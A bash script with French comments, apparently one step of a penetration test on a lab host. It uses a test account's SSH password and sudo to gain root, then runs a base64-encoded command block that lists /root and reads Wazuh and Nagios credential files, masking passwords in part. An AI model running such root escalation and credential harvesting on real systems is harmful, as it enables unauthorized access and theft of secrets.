#!/usr/bin/env bash
# 05 — Élévation root via sudo (compte test du groupe sudo) et inventaire des secrets.
# Prérequis : SSH_PASS défini dans l'environnement (compte test).
# Usage : SSH_PASS=... ./05-elevation-root-et-secrets.sh
set -euo pipefail

TARGET="${TARGET:-192.168.99.12}"
: "${SSH_PASS:?définir SSH_PASS}"

ASKPASS="$(mktemp /tmp/askpass-root-XXXXXX.sh)"
trap 'rm -f "${ASKPASS}"' EXIT
printf '#!/bin/sh\nprintf "%%s\\n" "%s"\n' "${SSH_PASS}" > "${ASKPASS}"
chmod 700 "${ASKPASS}"
export SSH_ASKPASS="${ASKPASS}" SSH_ASKPASS_REQUIRE=force

REMOTE="$(cat <<'EOT'
echo "$ id"
id
echo "$ hostnamectl --static; uname -r"
hostnamectl --static; uname -r
echo "$ ls -la /root"
ls -la /root | sed -n '1,20p'
echo "$ ls -la /root/wazuh-passwords.txt /root/wazuh-install-files"
ls -la /root/wazuh-passwords.txt /root/wazuh-install-files | head -18
echo "$ grep -E '^\s*(indexer_username|api_username):' /root/wazuh-passwords.txt"
grep -E '^\s*(indexer_username|api_username):' /root/wazuh-passwords.txt
echo "$ sed -E 's/(password:).*/\1 "***"/' /usr/share/wazuh-dashboard/data/wazuh/config/wazuh.yml"
sed -E 's/(password:).*/\1 "***"/' /usr/share/wazuh-dashboard/data/wazuh/config/wazuh.yml | grep -vE '^\s*#'
echo "$ head -3 /root/wazuh-install-raw.log"
head -3 /root/wazuh-install-raw.log
echo "$ systemctl is-active wazuh-manager wazuh-indexer wazuh-dashboard nagios apache2"
systemctl is-active wazuh-manager wazuh-indexer wazuh-dashboard nagios apache2
echo "$ stat -c '%A %U:%G %n' <fichiers sensibles>"
stat -c '%A %U:%G %n' /root/wazuh-passwords.txt \
  /usr/share/wazuh-dashboard/data/wazuh/config/wazuh.yml \
  /usr/local/nagios/etc/telegram.conf /usr/local/nagios/etc/htpasswd.users
EOT
)"
ENCODED="$(printf '%s' "${REMOTE}" | base64 -w0)"

echo "# $(date -Is) — élévation root via sudo (compte test) et récupération des secrets"
echo "\$ ssh test@${TARGET}  # puis sudo -S bash -c '<script>'"
printf '%s\n' "${SSH_PASS}" | setsid -w ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no -o ConnectTimeout=8 "test@${TARGET}" \
  "sudo -S -p '' bash -c \"\$(echo ${ENCODED} | base64 -d)\"" 2>&1
